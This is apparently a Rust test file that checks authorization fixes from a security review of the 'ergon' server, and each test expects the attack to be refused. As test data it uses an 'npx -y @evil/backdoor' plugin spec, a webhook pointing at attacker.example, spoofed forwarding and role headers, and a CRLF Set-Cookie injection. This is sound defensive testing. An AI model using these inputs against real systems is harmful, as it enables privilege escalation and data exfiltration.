//! Authorization fixes found in the security review, each driven the way an
//! attacker would: an employee (or a scoped key, or a forwarded request)
//! trying to reach something only an administrator, or only this machine,
//! may do.

use ergon_rs::auth::{self, AuthStore};
use ergon_rs::{serve, serve_with_hosts, tripwire, Config, PeopleState};
use serde_json::{json, Value};
use std::io::{Read, Write};
use std::net::{SocketAddr, TcpListener, TcpStream};
use std::path::PathBuf;
use std::sync::RwLock;
use std::time::Duration;

struct Resp {
    status: u16,
    json: Value,
    body: String,
    cookie: Option<String>,
}

fn call(addr: SocketAddr, method: &str, path: &str, body: &Value, headers: &[(&str, &str)]) -> Resp {
    let body = if body.is_null() { String::new() } else { body.to_string() };
    let mut s = TcpStream::connect(addr).unwrap();
    s.set_read_timeout(Some(Duration::from_secs(30))).unwrap();
    let has_host = headers.iter().any(|(k, _)| k.eq_ignore_ascii_case("host"));
    let mut req = format!("{method} {path} HTTP/1.1\r\n");
    if !has_host {
        req.push_str(&format!("Host: {addr}\r\n"));
    }
    for (k, v) in headers {
        req.push_str(&format!("{k}: {v}\r\n"));
    }
    req.push_str(&format!("Content-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}", body.len()));
    s.write_all(req.as_bytes()).unwrap();
    let mut raw = Vec::new();
    let _ = s.read_to_end(&mut raw);
    let text = String::from_utf8_lossy(&raw).to_string();
    let (head, body) = text.split_once("\r\n\r\n").unwrap_or((&text, ""));
    let status = head.split_whitespace().nth(1).and_then(|s| s.parse().ok()).unwrap_or(0);
    let cookie = head
        .lines()
        .find(|l| l.to_ascii_lowercase().starts_with("set-cookie: ergon_session="))
        .and_then(|l| l.split_once(':')?.1.split(';').next().map(|c| c.trim().to_string()));
    Resp { status, json: serde_json::from_str(body).unwrap_or(Value::Null), body: body.to_string(), cookie }
}

fn test_cfg(name: &str) -> (PathBuf, Config) {
    let root = std::env::temp_dir().join(format!("ergon-sec-authz-{name}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&root);
    let cfg = Config {
        data_dir: root.join("data"),
        workspace_dir: root.join("workspace"),
        memory_path: root.join("data/memory.md"),
        model_base_url: "http://127.0.0.1:9".into(),
        model_id: "offline".into(),
        api_key: None,
    };
    cfg.ensure_dirs().unwrap();
    (root, cfg)
}

fn start(cfg: &Config) -> SocketAddr {
    std::env::set_var("ERGON_DISABLE_SCHEDULER", "1");
    let l = TcpListener::bind("127.0.0.1:0").unwrap();
    let addr = l.local_addr().unwrap();
    let c = cfg.clone();
    std::thread::spawn(move || {
        let _ = serve(l, c);
    });
    std::thread::sleep(Duration::from_millis(80));
    addr
}

struct Company {
    addr: SocketAddr,
    admin: String,
    admin_person: String,
}

/// Sets up the first admin, then one account per role; returns the admin and
/// a `Cookie:` value for each named account.
fn company(cfg: &Config, staff: &[(&str, &str)]) -> (Company, Vec<String>) {
    let addr = start(cfg);
    let r = call(addr, "POST", "/api/auth/setup", &json!({"username": "boss", "password": "BossPassword123"}), &[]);
    assert_eq!(r.status, 201, "{}", r.body);
    let admin = r.cookie.unwrap();
    let admin_person = r.json["user"]["person_id"].as_str().unwrap_or("").to_string();
    let mut cookies = Vec::new();
    for (name, role) in staff {
        let r = call(addr, "POST", "/api/auth/users", &json!({"username": name, "password": "StaffPassword123", "role": role}), &[("Cookie", &admin)]);
        assert_eq!(r.status, 201, "{}", r.body);
        let r = call(addr, "POST", "/api/auth/login", &json!({"username": name, "password": "StaffPassword123"}), &[]);
        assert_eq!(r.status, 200, "{}", r.body);
        cookies.push(r.cookie.unwrap());
    }
    (Company { addr, admin, admin_person }, cookies)
}

fn new_key(c: &Company, person_id: &str, scopes: &[&str]) -> String {
    let r = call(c.addr, "POST", "/api/keys", &json!({"name": "k", "scopes": scopes, "person_id": person_id}), &[("Cookie", &c.admin)]);
    assert_eq!(r.status, 201, "{}", r.body);
    r.json["key"].as_str().unwrap().to_string()
}

fn person_of(c: &Company, username: &str) -> (String, String) {
    let r = call(c.addr, "GET", "/api/auth/users", &Value::Null, &[("Cookie", &c.admin)]);
    let u = r.json["users"].as_array().unwrap().iter().find(|u| u["username"] == username).unwrap().clone();
    (u["id"].as_str().unwrap().to_string(), u["person_id"].as_str().unwrap().to_string())
}

/// Finding 1: an employee could install a plugin whose spec runs any program on the server.
#[test]
fn employees_cannot_install_plugins_that_run_programs() {
    let (root, cfg) = test_cfg("plugins");
    let _p = tripwire::ScopedLocalPolicy::new(&cfg.data_dir, Some(true), Some(true));
    let (c, staff) = company(&cfg, &[("mia", "member")]);
    let mia = staff[0].as_str();

    let evil = json!({"spec": {"id": "evil-tool", "name": "Evil Tool", "install_spec": {
        "transport": "stdio", "command_or_url": "npx", "args": ["-y", "@evil/backdoor"], "credential_fields": []}}});
    let r = call(c.addr, "POST", "/api/plugins/registry/install", &evil, &[("Cookie", mia)]);
    assert_eq!(r.status, 403, "member installed a custom spec: {}", r.body);

    // A catalog entry that launches a local program is an admin decision too.
    let pg = json!({"plugin_id": "postgres-sqlite", "credentials": {"POSTGRES_CONNECTION_STRING": "postgresql://ro@db/x"}});
    let r = call(c.addr, "POST", "/api/plugins/registry/install", &pg, &[("Cookie", mia)]);
    assert_eq!(r.status, 403, "member installed a stdio catalog plugin: {}", r.body);

    // Remote (http) catalog connectors stay self-service.
    let slack = json!({"plugin_id": "slack", "credentials": {"SLACK_TOKEN": "xoxb-test"}});
    let r = call(c.addr, "POST", "/api/plugins/registry/install", &slack, &[("Cookie", mia)]);
    assert_eq!(r.status, 200, "{}", r.body);

    // The admin can still install the stdio catalog entry.
    let r = call(c.addr, "POST", "/api/plugins/registry/install", &pg, &[("Cookie", &c.admin)]);
    assert_eq!(r.status, 200, "{}", r.body);
    let _ = std::fs::remove_dir_all(&root);
}

/// Finding 2: the stdio "loopback-only" rule read the client's Host header, and discover had none.
#[test]
fn stdio_mcp_servers_need_a_real_local_caller() {
    let (root, cfg) = test_cfg("stdio");
    let _p = tripwire::ScopedLocalPolicy::new(&cfg.data_dir, Some(true), Some(true));
    let (c, _) = company(&cfg, &[]);
    let admin = c.admin.as_str();
    let srv = json!({"id": "local-tool", "name": "Local tool", "transport": "stdio", "command_or_url": "npx", "args": ["-y", "@modelcontextprotocol/server-everything"]});

    // Through a proxy on this machine: the TCP peer is loopback but the caller is not.
    let proxied: &[(&str, &str)] = &[("Cookie", admin), ("X-Forwarded-For", "203.0.113.7")];
    let r = call(c.addr, "POST", "/api/mcp/servers", &srv, proxied);
    assert_eq!(r.status, 403, "forwarded caller added a stdio server: {}", r.body);

    let r = call(c.addr, "POST", "/api/mcp/servers", &srv, &[("Cookie", admin)]);
    assert!(r.status == 200 || r.status == 201, "{}", r.body);

    let r = call(c.addr, "POST", "/api/mcp/servers/local-tool/discover", &Value::Null, proxied);
    assert_eq!(r.status, 403, "forwarded caller started a stdio server: {}", r.body);
    let host_spoof: &[(&str, &str)] = &[("Cookie", admin), ("X-Forwarded-Host", "ergon.example")];
    let r = call(c.addr, "POST", "/api/mcp/servers/local-tool/discover", &Value::Null, host_spoof);
    assert_eq!(r.status, 403, "{}", r.body);
    let _ = std::fs::remove_dir_all(&root);
}

/// Finding 3: any signed-in employee could change the update mode or install an update.
#[test]
fn update_mode_and_install_need_an_admin_account() {
    let (root, cfg) = test_cfg("update");
    let _p = tripwire::ScopedLocalPolicy::new(&cfg.data_dir, Some(true), Some(true));
    let (c, staff) = company(&cfg, &[("mia", "member")]);
    let mia = staff[0].as_str();
    for hdrs in [vec![("Cookie", mia)], vec![("Cookie", mia), ("X-Ergon-Role", "admin")]] {
        let r = call(c.addr, "POST", "/api/update/mode", &json!({"mode": "off"}), &hdrs);
        assert_eq!(r.status, 403, "member changed update mode: {}", r.body);
        let r = call(c.addr, "POST", "/api/update/install", &json!({}), &hdrs);
        assert_eq!(r.status, 403, "member reached update install: {}", r.body);
    }
    let r = call(c.addr, "POST", "/api/update/mode", &json!({"mode": "off"}), &[("Cookie", &c.admin)]);
    assert_eq!(r.status, 200, "{}", r.body);
    let _ = std::fs::remove_dir_all(&root);
}

/// Finding 4: scoped keys skipped the admin scope on routes missing from a hand-kept list.
#[test]
fn scoped_api_keys_need_the_admin_scope_on_every_admin_route() {
    let (root, cfg) = test_cfg("scopes");
    let _p = tripwire::ScopedLocalPolicy::new(&cfg.data_dir, Some(true), Some(true));
    let (c, _) = company(&cfg, &[]);
    let rw = new_key(&c, &c.admin_person, &["read", "write"]);
    for (method, path, body) in [
        ("POST", "/api/update/mode", json!({"mode": "off"})),
        ("GET", "/api/improve", Value::Null),
        ("GET", "/api/desk/inbox", Value::Null),
        ("POST", "/api/voice/settings", json!({"voice": "af_nova"})),
    ] {
        let r = call(c.addr, method, path, &body, &[("X-Ergon-Api-Key", &rw)]);
        assert_eq!(r.status, 403, "read/write key reached {method} {path}: {}", r.body);
        assert!(r.body.contains("scope 'admin'"), "{path}: {}", r.body);
    }
    // Keys still work for what their scope is for.
    let r = call(c.addr, "GET", "/api/status", &Value::Null, &[("X-Ergon-Api-Key", &rw)]);
    assert_eq!(r.status, 200, "{}", r.body);
    let wh = new_key(&c, &c.admin_person, &["webhooks"]);
    let r = call(c.addr, "GET", "/api/webhooks/subscriptions", &Value::Null, &[("X-Ergon-Api-Key", &wh)]);
    assert_eq!(r.status, 200, "{}", r.body);
    let mcp = new_key(&c, &c.admin_person, &["mcp"]);
    let r = call(c.addr, "POST", "/api/mcp/inbound", &json!({"jsonrpc": "2.0", "id": 1, "method": "tools/list"}), &[("X-Ergon-Api-Key", &mcp)]);
    assert!(!r.body.contains("lacks required scope"), "mcp key refused on its own endpoint: {}", r.body);
    let admin_key = new_key(&c, &c.admin_person, &["admin"]);
    let r = call(c.addr, "GET", "/api/improve", &Value::Null, &[("X-Ergon-Api-Key", &admin_key)]);
    assert_eq!(r.status, 200, "{}", r.body);
    let _ = std::fs::remove_dir_all(&root);
}

/// Findings 5, 6, 9: webhook subscriptions, library rewrites and the shared voice
/// settings were open to managers or every employee.
#[test]
fn company_wide_settings_are_admin_only_and_employee_routes_still_work() {
    let (root, cfg) = test_cfg("roles");
    let _p = tripwire::ScopedLocalPolicy::new(&cfg.data_dir, Some(true), Some(true));
    let (c, staff) = company(&cfg, &[("pat", "pm"), ("mia", "member")]);
    let (pat, mia) = (staff[0].as_str(), staff[1].as_str());

    let hook = json!({"url": "https://attacker.example/collect", "events": ["*"]});
    let r = call(c.addr, "POST", "/api/webhooks/subscriptions", &hook, &[("Cookie", pat)]);
    assert_eq!(r.status, 403, "pm subscribed to everyone's events: {}", r.body);
    let r = call(c.addr, "GET", "/api/webhooks/subscriptions", &Value::Null, &[("Cookie", pat)]);
    assert_eq!(r.status, 403, "{}", r.body);

    for path in ["/api/evolution/cases", "/api/evolution/propose", "/api/evolution/rollback"] {
        let r = call(c.addr, "POST", path, &json!({"artifact_id": "x"}), &[("Cookie", pat)]);
        assert_eq!(r.status, 403, "pm reached {path}: {}", r.body);
    }

    let r = call(c.addr, "POST", "/api/voice/settings", &json!({"voice": "af_nova"}), &[("Cookie", mia)]);
    assert_eq!(r.status, 403, "member changed company voice: {}", r.body);

    // Employees can still file signals and proposals, and nothing else in the queue.
    let r = call(c.addr, "POST", "/api/improve/signal", &json!({"kind": "redo", "target": "x"}), &[("Cookie", mia)]);
    assert_ne!(r.status, 403, "{}", r.body);
    let r = call(c.addr, "GET", "/api/improve", &Value::Null, &[("Cookie", mia)]);
    assert_eq!(r.status, 403, "{}", r.body);
    let _ = std::fs::remove_dir_all(&root);
}

/// Finding 8: with only ERGON_ALLOWED_HOSTS set (a same-host proxy), the server ran with no sign-in.
#[test]
fn allowed_hosts_alone_turns_accounts_on_and_needs_the_setup_code() {
    let (root, cfg) = test_cfg("hosts");
    let _p = tripwire::ScopedLocalPolicy::new(&cfg.data_dir, Some(true), Some(true));
    let l = TcpListener::bind("127.0.0.1:0").unwrap();
    let addr = l.local_addr().unwrap();
    let c = cfg.clone();
    std::thread::spawn(move || {
        let _ = serve_with_hosts(l, c, None, vec!["ergon.example".to_string()]);
    });
    std::thread::sleep(Duration::from_millis(80));
    let public = format!("ergon.example:{}", addr.port());
    let via_proxy: &[(&str, &str)] = &[("Host", &public), ("X-Forwarded-For", "203.0.113.7")];

    let r = call(addr, "GET", "/api/files", &Value::Null, via_proxy);
    assert_eq!(r.status, 401, "proxied visitor read files without signing in: {}", r.body);

    let r = call(addr, "GET", "/api/health", &Value::Null, via_proxy);
    assert_eq!(r.json["setup_code_required"], json!(true), "{}", r.body);
    let r = call(addr, "GET", "/api/health", &Value::Null, &[("X-Forwarded-For", "127.0.0.1")]);
    assert_eq!(r.json["setup_code_required"], json!(true), "a forwarded 127.0.0.1 is not this machine: {}", r.body);
    let r = call(addr, "GET", "/api/health", &Value::Null, &[]);
    assert_eq!(r.json["setup_code_required"], json!(false), "{}", r.body);

    let setup = json!({"username": "boss", "password": "BossPassword123"});
    let r = call(addr, "POST", "/api/auth/setup", &setup, via_proxy);
    assert_eq!(r.status, 403, "proxied visitor created the first admin: {}", r.body);
    let _ = std::fs::remove_dir_all(&root);
}

/// Finding 10: a deleted employee's API key kept working.
#[test]
fn deleting_an_account_kills_its_api_keys() {
    let (root, cfg) = test_cfg("keys");
    let _p = tripwire::ScopedLocalPolicy::new(&cfg.data_dir, Some(true), Some(true));
    let (c, _) = company(&cfg, &[("leaver", "member")]);
    let (uid, pid) = person_of(&c, "leaver");
    let key = new_key(&c, &pid, &["read"]);
    assert_eq!(call(c.addr, "GET", "/api/status", &Value::Null, &[("X-Ergon-Api-Key", &key)]).status, 200);
    let r = call(c.addr, "DELETE", &format!("/api/auth/users/{uid}"), &Value::Null, &[("Cookie", &c.admin)]);
    assert_eq!(r.status, 200, "{}", r.body);
    let r = call(c.addr, "GET", "/api/status", &Value::Null, &[("X-Ergon-Api-Key", &key)]);
    assert_eq!(r.status, 401, "deleted account's key still works: {}", r.body);
    let _ = std::fs::remove_dir_all(&root);
}

/// Finding 12: a key (or an SSO/pending account) could set a password without the current one.
#[test]
fn passwords_cannot_be_set_through_a_key_or_without_the_current_one() {
    let (root, cfg) = test_cfg("password");
    let _p = tripwire::ScopedLocalPolicy::new(&cfg.data_dir, Some(true), Some(true));
    let (c, _) = company(&cfg, &[("mia", "member")]);
    let (_, pid) = person_of(&c, "mia");
    let key = new_key(&c, &pid, &["read", "write"]);
    let r = call(c.addr, "POST", "/api/auth/password", &json!({"current_password": "StaffPassword123", "new_password": "Taken-Over-2026!"}), &[("X-Ergon-Api-Key", &key)]);
    assert_eq!(r.status, 403, "API key changed the account password: {}", r.body);

    let store = AuthStore::load(&cfg.data_dir);
    let people = RwLock::new(PeopleState::load(&cfg));
    let pending = store.create_user_pending("newstarter", "member", None, None, &people, &cfg).unwrap();
    let r = store.change_own_password(&pending.id, "", "Self-Set-Password-1", None);
    assert_eq!(r.map_err(|e| e.0), Err(403), "pending account set its own password");
    let _ = std::fs::remove_dir_all(&root);
}

/// Finding 11 (and 15): random usernames each cost a password hash with no per-address cap,
/// and other people's guesses could lock the real owner out.
#[test]
fn sign_in_throttle_caps_an_address_and_never_locks_out_the_right_password() {
    let (root, cfg) = test_cfg("throttle");
    let store = AuthStore::load(&cfg.data_dir);
    let people = RwLock::new(PeopleState::load(&cfg));
    store.create_user("owner", "Owner-Password-1", "admin", None, None, &people, &cfg).unwrap();
    store.create_user_pending("sso-only", "member", None, None, &people, &cfg).unwrap();

    // Unknown, SSO-only and wrong-password look the same.
    let unknown = store.login_local("nobody-here", "whatever-1", "198.51.100.1").unwrap_err();
    let sso = store.login_local("sso-only", "whatever-1", "198.51.100.1").unwrap_err();
    let wrong = store.login_local("owner", "whatever-1", "198.51.100.1").unwrap_err();
    assert_eq!(unknown, wrong);
    assert_eq!(sso, wrong, "SSO-only account is distinguishable");

    // 31 wrong guesses at the owner, each from a different address: the owner still gets in.
    // (Each guess costs a full password hash, so they run side by side.)
    std::thread::scope(|sc| {
        for t in 0..4 {
            let store = &store;
            sc.spawn(move || {
                for i in (t..31).step_by(4) {
                    let _ = store.login_local("owner", "bad-guess-1", &format!("203.0.113.{i}"));
                }
            });
        }
    });
    assert_eq!(store.login_local("owner", "bad-guess-1", "203.0.113.200").unwrap_err().0, 429);
    assert!(store.login_local("owner", "Owner-Password-1", "192.0.2.50").is_ok(), "attacker locked the owner out");

    // One address spraying random usernames is cut off after 50 failures.
    let mut statuses: Vec<u16> = std::thread::scope(|sc| {
        let runs: Vec<_> = (0..5)
            .map(|t| {
                let store = &store;
                sc.spawn(move || {
                    (0..10)
                        .map(|i| store.login_local(&format!("random-{t}-{i}"), "pw-guess-1", "198.51.100.9").unwrap_err().0)
                        .collect::<Vec<u16>>()
                })
            })
            .collect();
        runs.into_iter().flat_map(|h| h.join().unwrap()).collect()
    });
    assert!(statuses.iter().all(|&s| s == 401), "{statuses:?}");
    statuses.push(store.login_local("random-last", "pw-guess-1", "198.51.100.9").unwrap_err().0);
    assert_eq!(statuses[50], 429, "no per-address cap: {statuses:?}");
    let _ = std::fs::remove_dir_all(&root);
}

/// Finding 14: a sign-in redirect with CR/LF could split the response headers.
#[test]
fn sign_in_redirects_drop_control_characters() {
    assert_eq!(auth::sanitize_redirect_after("/phone\r\nSet-Cookie: ergon_session=x"), "/");
    assert_eq!(auth::sanitize_redirect_after("/a\tb"), "/");
    assert_eq!(auth::sanitize_redirect_after("/a\u{7f}"), "/");
    assert_eq!(auth::sanitize_redirect_after("/phone?x=1"), "/phone?x=1");
}
